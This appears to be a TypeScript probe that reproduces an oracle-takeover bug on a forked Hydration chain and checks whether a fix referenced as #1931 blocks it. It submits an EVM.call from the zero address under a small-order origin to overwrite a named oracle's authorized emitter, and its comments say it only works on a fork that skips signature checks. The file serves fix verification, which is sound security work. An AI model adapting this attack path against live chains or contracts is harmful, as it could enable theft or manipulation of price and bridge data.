/**
 * PROBE (Hydration `0x0` EVM-origin → oracle takeover: reproduce + verify the #1931 fix).
 *
 * Submits `EVM.call{ source: 0x0, target: SPY oracle, input: setAuthorizedEmitter(30, <dummy>) }`
 * under the small-order origin `0x00…0080`, then reports whether the runtime accepted it and whether
 * the oracle's chain-30 emitter changed.
 *
 *   - CURRENT runtime          → accepted, emitter changes   → bug reproduced.
 *   - #1931-patched runtime     → `BadOrigin`, emitter intact → fix verified.
 *
 * To check the fix, re-run against a fork whose runtime is your patched build — either pin
 * CHOPSTICKS_BLOCK to a block that already carries it, or override `:code` via Network.setStorage
 * with the patched wasm (see the `PATCHED_WASM` hook below).
 *
 * ── SAFETY ─────────────────────────────────────────────────────────────────────────────────────
 * This works ONLY because the module forks with `mock-signature-host: true` (see lib/network.ts),
 * which skips signature verification. The extrinsic this probe builds carries a DUMMY signature, NOT
 * the ZIP-215 small-order forgery, so a real node (mainnet, any un-patched Substrate chain) rejects
 * it at the signature layer. It is not a portable exploit, and it does not reproduce the signature
 * forgery — that half of the fix is verified separately by the sp-core `verify()` unit test.
 *
 *   npx tsx chopsticks/probes/_probeOracle0xOriginFix.ts
 */
import { fileURLToPath } from "node:url";

import { createPublicClient, http, parseAbi, encodeFunctionData, hexToBytes, type Hex } from "viem";
import { Binary } from "polkadot-api";
import { getPolkadotSigner } from "polkadot-api/signer";

import { hydration as hydrationDescriptor } from "@galacticcouncil/descriptors";

import { configs } from "../lib/configs";
import { getEventsAt } from "../lib/queries";
import { spawn, type Network } from "../lib/network";
import { toJson } from "../lib/utils";

// ─── Config ──────────────────────────────────────────────────────

const SPY_ORACLE = "0x3b6e3469d8e64e306f235838e0fdf7b4d60a39ce" as const;

const ZERO_H160 = "0x0000000000000000000000000000000000000000" as const;

/** The forgeable small-order signer: 0x00…0080 (byte[31] = 0x80). */
const SMALL_ORDER_PUB = (() => {
  const k = new Uint8Array(32);
  k[31] = 0x80;
  return k;
})();

/** EVM-derived substrate account of H160 0x0: b"ETH\0" ++ 20-byte address ++ 8 zero bytes. */
const EVM_ZERO_ACCOUNT = "0x4554480000000000000000000000000000000000000000000000000000000000" as const;
/** Native account of the small-order signer (the 32-byte public key itself). */
const SIGNER_ACCOUNT = "0x0000000000000000000000000000000000000000000000000000000000000080" as const;

// Obvious junk — a probe marker, not the attacker's real Base emitter.
const DUMMY_EMITTER = `0x${"11".repeat(32)}` as Hex;
const BASE_CHAIN_ID = 30;

// TODO(verify against your chain): Hydration EVM gas currency + a generous gas price.
const GAS_ASSET = 20; // WETH on Hydration (EVM gas token)
const GAS_LIMIT = 300_000n;
const MAX_FEE_PER_GAS = 100_000_000n; // 0.1 gwei, well above min

/** Encode a U256 as the runtime's [u64; 4] little-endian limbs (what EVM.call expects). */
const u256 = (v: bigint): [bigint, bigint, bigint, bigint] => {
  const M = (1n << 64n) - 1n;
  return [v & M, (v >> 64n) & M, (v >> 128n) & M, (v >> 192n) & M];
};

const ORACLE_ABI = parseAbi([
  "function owner() view returns (address)",
  "function authorizedEmitters(uint16) view returns (bytes32)",
  "function setAuthorizedEmitter(uint16 sourceChain, bytes32 sourceAddress)",
]);

// mock-signature-host ignores the signature bytes — a zero signature is accepted.
const mockSigner = getPolkadotSigner(SMALL_ORDER_PUB, "Ed25519", async () => new Uint8Array(64));

// ─── Fork prep ───────────────────────────────────────────────────

/**
 * Fund the fee payer (the small-order native account, in HDX) and the EVM gas payer (H160 0x0's
 * derived account, in the gas asset). Shapes follow chopsticks' human-readable storage override;
 * adjust the asset id / struct fields to your runtime if they differ.
 */
async function fundForkAccounts(net: Network): Promise<void> {
  await net.setStorage({
    System: {
      Account: [[[SIGNER_ACCOUNT], { providers: 1, data: { free: 10_000n * 10n ** 12n } }]],
    },
    Tokens: {
      Accounts: [[[EVM_ZERO_ACCOUNT, GAS_ASSET], { free: 10n ** 18n }]],
    },
  });
}

// ─── Run ─────────────────────────────────────────────────────────

async function main(): Promise<void> {
  const net = await spawn(configs.hydration);
  const pub = createPublicClient({
    transport: http(net.url.replace("ws://", "http://").replace("[::]", "127.0.0.1")),
  });

  try {
    // The runtime the fork executes: the on-chain `:code`, or CHOPSTICKS_WASM's when it is set.
    const { specName, specVersion } = await net.chain.head.runtimeVersion;
    console.log(`runtime                 : ${specName} spec_version ${specVersion}`);
    console.log(`wasm override           : ${process.env.CHOPSTICKS_WASM ?? "none (on-chain :code)"}`);

    const owner = (await pub.readContract({
      address: SPY_ORACLE,
      abi: ORACLE_ABI,
      functionName: "owner",
    })) as Hex;
    const emitterBefore = (await pub.readContract({
      address: SPY_ORACLE,
      abi: ORACLE_ABI,
      functionName: "authorizedEmitters",
      args: [BASE_CHAIN_ID],
    })) as Hex;
    console.log(`SPY oracle owner        : ${owner}`);
    console.log(`authorizedEmitters(30) before: ${emitterBefore}`);

    await fundForkAccounts(net);

    const api = net.client.getTypedApi(hydrationDescriptor);
    const input = encodeFunctionData({
      abi: ORACLE_ABI,
      functionName: "setAuthorizedEmitter",
      args: [BASE_CHAIN_ID, DUMMY_EMITTER],
    });

    const call = api.tx.EVM.call({
      source: ZERO_H160,
      target: SPY_ORACLE,
      input: hexToBytes(input),
      value: u256(0n),
      gas_limit: GAS_LIMIT,
      max_fee_per_gas: u256(MAX_FEE_PER_GAS),
      max_priority_fee_per_gas: undefined,
      nonce: undefined,
      access_list: [],
      authorization_list: [],
    });

    const signed = await call.sign(mockSigner); // Uint8Array — mock-signature-host ignores it
    const signedHex = Binary.toHex(signed) as `0x${string}`;

    // Ask the runtime whether it would accept the extrinsic at all. A block drops an invalid one
    // silently, so this is the only place its rejection reason (BadProof, Call, Custom…) shows up.
    let validity: string;
    try {
      const v = await net.chain.validateExtrinsic(signedHex);
      validity = v.isOk ? "valid" : `invalid ${JSON.stringify(v.asErr.toHuman())}`;
    } catch (err) {
      validity = `validation call failed: ${(err as Error).message}`;
    }

    const block = await net.chain.newBlock({ transactions: [signedHex] });
    const included = (await block.extrinsics).includes(signedHex);

    const events = await getEventsAt(net, block.hash);

    // Decode the real dispatch result — not just "some ExtrinsicFailed exists". Only a
    // dispatch_error of BadOrigin is evidence of the #1931 guard; a Module/Token/payment error
    // means the call never reached the oracle for an unrelated reason (fees, gas asset, funding).
    const failed = events.find(
      (e) => e.event.type === "System" && e.event.value.type === "ExtrinsicFailed",
    );
    const dispatchError =
      failed?.event.type === "System" && failed.event.value.type === "ExtrinsicFailed"
        ? failed.event.value.value.dispatch_error
        : undefined;
    const isBadOrigin = dispatchError?.type === "BadOrigin";

    // A substrate `EVM.call` reports through pallet_evm's own events: `EVM.Executed` on success,
    // `EVM.ExecutedFailed` on a revert (the extrinsic itself still succeeds).
    const evmExec = events.find(
      (e) =>
        e.event.type === "EVM" &&
        (e.event.value.type === "Executed" || e.event.value.type === "ExecutedFailed"),
    );
    const evmResult = evmExec?.event.type === "EVM" ? evmExec.event.value.type : undefined;

    const emitterAfter = (await pub.readContract({
      address: SPY_ORACLE,
      abi: ORACLE_ABI,
      functionName: "authorizedEmitters",
      args: [BASE_CHAIN_ID],
    })) as Hex;

    console.log(`\nsubmitted EVM.call{ source: 0x0 } as origin 0x00…0080 → block #${block.number}`);
    console.log(`validity                     : ${validity}`);
    console.log(`included in block            : ${included ? "yes" : "NO (dropped by the block builder)"}`);
    console.log(`authorizedEmitters(30) after : ${emitterAfter}`);
    if (included) {
      console.log(`dispatch error               : ${dispatchError ? toJson(dispatchError, 0) : "none (ExtrinsicSuccess)"}`);
      console.log(`evm result                   : ${evmResult ?? "n/a (call never ran)"}`);
    }

    const seized = emitterAfter.toLowerCase() === DUMMY_EMITTER.toLowerCase();
    if (seized) {
      console.log("\n❌ VULNERABLE: 0x0 origin set the emitter — this runtime is unpatched.");
    } else if (!included) {
      console.log("\n🚫 REJECTED before inclusion — the call never dispatched, so BadOrigin can't show.");
      console.log(`    Validity above says why. A signer/origin rejection is the fix working at the`);
      console.log(`    transaction-validity layer; a decode/format error means the probe's extrinsic`);
      console.log(`    doesn't fit this runtime and proves nothing.`);
    } else if (isBadOrigin) {
      console.log("\n✅ FIXED: 0x0 origin rejected (BadOrigin), emitter unchanged — #1931 holds.");
    } else {
      console.log(`\n⚠️  INCONCLUSIVE — emitter unchanged but the failure is not BadOrigin.`);
      console.log(`    The EVM.call never set the emitter; see dispatch error / exit reason above.`);
      console.log(toJson(events, 2));
    }
  } finally {
    net.client.destroy();
    await net.close();
  }
}

if (import.meta.url === `file://${process.argv[1]}` || fileURLToPath(import.meta.url) === process.argv[1]) {
  main().catch((err) => {
    console.error(err);
    process.exit(1);
  });
}
